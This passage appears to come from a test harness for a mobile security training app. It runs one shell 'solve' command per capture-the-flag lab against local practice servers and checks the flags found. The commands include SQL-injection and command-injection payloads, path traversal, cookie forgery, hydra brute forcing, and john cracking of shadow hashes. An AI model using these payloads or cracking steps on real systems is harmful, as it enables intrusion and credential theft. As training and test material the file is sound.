    "logs-02": "grep -i 'union' access.log | awk '{print \"MOBSEC{\" $1 \"}\"}'",
    "pass-01": "cp hash.txt /tmp/h.txt; john --format=raw-md5 --wordlist=words.txt /tmp/h.txt >/dev/null 2>&1; echo \"MOBSEC{$(john --show --format=raw-md5 /tmp/h.txt | head -1 | cut -d: -f2)}\"",
    "pass-02": "sleep 1; pw=$(hydra -l admin -P words.txt -s 8081 127.0.0.1 http-get / 2>/dev/null | grep -o 'password: [^ ]*' | cut -d' ' -f2); curl -s -u admin:$pw http://127.0.0.1:8081/",
    "pass-03": "for w in $(cat words.txt); do unzip -o -q -P \"$w\" secret.zip 2>/dev/null && break; done; cat flag.txt",
    "web-01": "sleep 1; curl -s http://127.0.0.1:8080/robots.txt | grep Disallow | awk '{print $2}' | xargs -I{} curl -s http://127.0.0.1:8080{}",
    "web-02": "sleep 1; d=$(ffuf -s -u http://127.0.0.1:8082/FUZZ/ -w paths.txt -mc 200 2>/dev/null | head -1); curl -s http://127.0.0.1:8082/$d/",
    "web-03": "sleep 1; curl -si http://127.0.0.1:8083/",
    "web-04": "sleep 1; curl -s -b 'role=admin' http://127.0.0.1:8084/",
    "net-01": "sleep 1; printf 'HELLO\\n' | nc -w 2 127.0.0.1 9001",
    "net-02": "tcpdump -r capture.pcap -A 2>/dev/null | grep -o 'password=MOBSEC{[^}]*}' | cut -d= -f2",
    "forensics-01": "strings holiday.png | grep -o 'MOBSEC{[^}]*}'",
    "forensics-02": "file report.pdf; unzip -o -q report.pdf && cat notes.txt",
    "linux-07": "awk -F: '$3 == 0 && $1 != \"root\" {print $5}' passwd",
    "linux-08": "MODE=debug ./run.sh",
    "linux-09": "cat $(find data -size 1337c)",
    "net-03": "sleep 1; nc -w 2 127.0.0.1 9002 </dev/null",
    "net-04": "sleep 1; p=$(nmap -sT -p 9100-9200 127.0.0.1 | grep open | cut -d/ -f1); nc -w 2 127.0.0.1 $p </dev/null",
    "crypto-03": "python3 -c \"s=open('message.txt').read()\nfor k in range(1,26): print(''.join(chr((ord(c)-b-k)%26+b) if c.isalpha() else c for c in s for b in [65 if c.isupper() else 97]))\" | grep '^MOBSEC'",
    "crypto-04": "python3 -c \"d=open('secret.bin','rb').read();k=d[0]^ord('M');print(bytes(b^k for b in d).decode())\"",
    "crypto-05": "python3 -c \"\nimport hashlib,re\nt=open('leak.txt').read();s=re.search('salt: (.*)',t)[1];h=re.search('password\\): (.*)',t)[1]\nfor w in open('words.txt').read().split():\n  if hashlib.sha256((s+w).encode()).hexdigest()==h: print('MOBSEC{'+w+'}')\"",
    "prog-01": "sleep 1; python3 -c \"\nimport socket\nf=socket.create_connection(('127.0.0.1',9003)).makefile('rw')\nwhile True:\n  l=f.readline(); print(l,end='')\n  if '?' not in l: break\n  a,b=l.split(' = ')[0].split(' + '); f.write(str(int(a)+int(b))+'\\n'); f.flush()\"",
    "pass-04": "cp shadow /tmp/sh.txt; john --format=sha512crypt --wordlist=words.txt /tmp/sh.txt >/dev/null 2>&1; echo \"MOBSEC{$(john --show --format=sha512crypt /tmp/sh.txt | grep brahim | cut -d: -f2)}\"",
    "web-05": "sleep 1; curl -s http://127.0.0.1:8085/",
    "web-06": "sleep 1; curl -s 'http://127.0.0.1:8086/profile?id=0'",
    "web-07": "sleep 1; curl -s -d \"user=admin' --&password=x\" http://127.0.0.1:8087/login",
    "web-08": "sleep 1; curl -s 'http://127.0.0.1:8088/check?host=x;cat%20flag.txt'",
    "web-09": "sleep 1; curl -s -b \"token=$(printf '{\"user\": \"admin\"}' | base64)\" http://127.0.0.1:8089/",
    "web-10": "sleep 1; curl -s 'http://127.0.0.1:8090/download?file=../secret/flag.txt'",
    "net-05": "tcpdump -r traffic.pcap -n 2>/dev/null | awk '{print $3}' | cut -d. -f1-4 | sort | uniq -c | sort -rn | head -1 | awk '{print \"MOBSEC{\" $2 \"}\"}'",
    "net-06": "tcpdump -r ftp.pcap -A 2>/dev/null | tr -d '\\n\\r' | grep -o 'PASS MOBSEC{[^}]*}' | sed 's/.*\\.\\.\\.//' ; strings ftp.pcap | tr -d '\\n' | grep -o 'MOBSEC{[^}]*}'",
    "sys-01": "cat $(find opt -perm -o+w -type f)",
    "sys-02": "grep -o 'MOBSEC{[^}]*}' home/samir/.bash_history",
    "sys-03": "grep -ri password srv/",
    "sys-04": "grep karim sudoers | awk -F/ '{print \"MOBSEC{\" $NF \"}\"}'",
    "logs-03": "grep Accepted auth.log | awk '{print \"MOBSEC{\" $11 \"_\" $9 \"}\"}'",
    "forensics-03": "unzip -o -q notes.docx && cat word/media/comment_backup.txt",
    "forensics-04": "unzip -o -q cat.png 2>/dev/null; cat plans.txt",
    "soc-01": "grep 'cmd=' access.log | head -1 | cut -d: -f2-4 | cut -d' ' -f1 | awk '{print \"MOBSEC{\" $1 \"}\"}'",
    "adv-01": "python3 -c \"\nimport re\nK=eval(re.search('K = (.*)',open('checker.py').read())[1])\nprint(''.join(chr((k-i)^0x21) for i,k in enumerate(K))[::-1])\"",
    "adv-02": "python3 -c \"\nd=open('image.ppm','rb').read().split(b'\\n',3)[3]\nbs=[int(''.join(str(b&1) for b in d[i:i+8]),2) for i in range(0,len(d),8)]\nprint(bytes(bs[:bs.index(0)]).decode())\"",
    "mob-01": "unzip -o -q shopnotes-decoded.apk -d app && grep admin_unlock_code app/res/values/strings.xml",
    "mob-02": "grep -o 'auth_blob\">[^<]*' data/data/com.example.notes/shared_prefs/session.xml | cut -d'>' -f2 | base64 -d",
    "cont-01": "mkdir -p img && tar xf shopapp-1.2.tar -C img && for l in img/*/layer.tar; do tar xOf $l app/.env 2>/dev/null; done",
    "cont-02": "echo \"MOBSEC{$(awk '/^  [a-z]+:$/{s=$1} /privileged: true/{print s}' docker-compose.yml | tr -d :)_$(grep -o 'cap_add: \\[[A-Z_]*' docker-compose.yml | cut -d[ -f2)}\"",
    "mal-01": "grep '^P=' update.sh | cut -d\"'\" -f2 | base64 -d | gunzip | grep -o 'C2=\"[^\"]*\"' | cut -d'\"' -f2 | sed 's/.*/MOBSEC{&}/'",
    "mal-02": "sha256sum quarantine/* > /tmp/h.txt; grep -o '^[0-9a-f]\\{64\\}' iocs.txt | grep -F -f - /tmp/h.txt | awk '{print $2}' | xargs strings | grep -o 'MOBSEC{[^}]*}'",
    "osint-01": "set -- $(strings post_photo.png | grep -o '[0-9.]* N, [0-9.]* W' | tr -d ','); awk -F, -v la=$1 -v lo=-$3 'NR>1{d=($2-la)^2+($3-lo)^2; if(n==\"\"||d<b){b=d;n=$1}} END{print \"MOBSEC{\" n \"}\"}' gazetteer.csv",
    "osint-02": "e=$(grep 'night_owl_77 <' git_log.txt | head -1 | grep -o '<[^>]*>' | tr -d '<>'); grep -A1 \"by $e\" pastes.txt | grep -o 'MOBSEC{[^}]*}'",
    "adv-03": "sleep 1; c=$(curl -s http://127.0.0.1:8091/old/creds.bak); curl -s -H \"Authorization: Basic $c\" -b level=admin http://127.0.0.1:8091/admin",
}

ok = 0
FOUND = {}
for lab in CAT:
    d = tempfile.mkdtemp()
    with tarfile.open(os.path.join(HERE, "..", "app", "assets", "mobsec", lab["archive"])) as t:
        t.extractall(d, filter="tar")
    root = os.path.join(d, lab["id"])
    for rel, mode in lab.get("perms", []):  # as the app does at install
        os.chmod(os.path.join(root, "files", rel), int(mode, 8))
    pid = None
    if os.path.exists(os.path.join(root, "start.sh")):
        subprocess.run(["sh", os.path.join(root, "start.sh")], check=True)
        time.sleep(0.5)
        pid = open(os.path.join(root, "server.pid")).read().strip()
    try:
        out = subprocess.run(["sh", "-c", SOLVE[lab["id"]]], cwd=os.path.join(root, "files"), capture_output=True, text=True, timeout=120).stdout
    finally:
        if pid:
            subprocess.run(["kill", pid])
    flags = re.findall(r"MOBSEC\{[^}]*\}", out)
    good = any(hashlib.sha256(f.encode()).hexdigest() == lab["flag_sha256"] for f in flags)
    if good:
        FOUND[lab["id"]] = next(f for f in flags if hashlib.sha256(f.encode()).hexdigest() == lab["flag_sha256"])
    ok += good
    print(f"{'PASS' if good else 'FAIL'}  {lab['id']:13} {flags[:1]}")
    shutil.rmtree(d)
print(f"{ok}/{len(CAT)} labs solved")

# Lessons must teach, not hand out answers: no flag value, and no host- or address-like part of a
# flag (anything with a digit or a dot), may appear in a lesson.
_lessons = open(os.path.join(HERE, "..", "app", "lib", "mobsec", "lessons.dart"), encoding="utf-8").read()
_leaks = []
for _lab, _flag in FOUND.items():
    _inner = _flag[len("MOBSEC{"):-1]
    if _inner.startswith("det_"):
        continue
    for _tok in {_inner, *re.split(r"[_]", _inner)}:
        if (_tok == _inner or re.search(r"[0-9.]", _tok)) and len(_tok) >= 4 and _tok not in {"find"} and _tok in _lessons:
            _leaks.append((_lab, _tok))
print("lesson leaks:", _leaks or "none")

